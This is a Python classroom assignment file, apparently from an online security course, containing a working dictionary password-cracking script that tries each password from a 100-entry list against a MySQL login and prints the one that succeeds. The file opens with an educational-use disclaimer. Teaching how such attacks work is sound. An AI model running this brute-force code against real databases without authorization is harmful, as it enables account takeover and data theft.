"""
Filename: password_cracker.py
Title: M6_Prj_3
Description: Securing the Taxes Web App
Author: Colorado Online
Student Name: [Enter your full name here]

Disclaimer: 
    
    The code and instructions provided are intended solely for educational purposes. They are designed to help learners understand security concepts and practices in a controlled, academic environment.

    Do not use this code or any related techniques to perform penetration testing or security assessments on production systems, live environments, or systems under active development without proper authorization.

    The instructor and course facilitators are not responsible for any misuse of the materials or any consequences resulting from unauthorized testing or deployment. 

"""
import mysql.connector
from mysql.connector import Error

# Prompt user for database connection details
host = input("Host: ")
port = input("Port: ")
database = input("Database: ")
user = input("User: ")

# Read passwords from the dictionary file
with open('100_db_passwords.txt', 'r') as f:
    passwords = [line.strip() for line in f if line.strip()]

# Try each password until a successful connection is made
for password in passwords:
    try:
        connection = mysql.connector.connect(
            host=host,
            port=port,
            database=database,
            user=user,
            password=password
        )
        if connection.is_connected():
            print(f"✅ Successfully connected using password: {password}")
            connection.close()
            break
    except Error:
        print(f"❌ Failed to connect using password: {password}")
else:
    print("🚫 Could not connect using any of the passwords in the dictionary.")
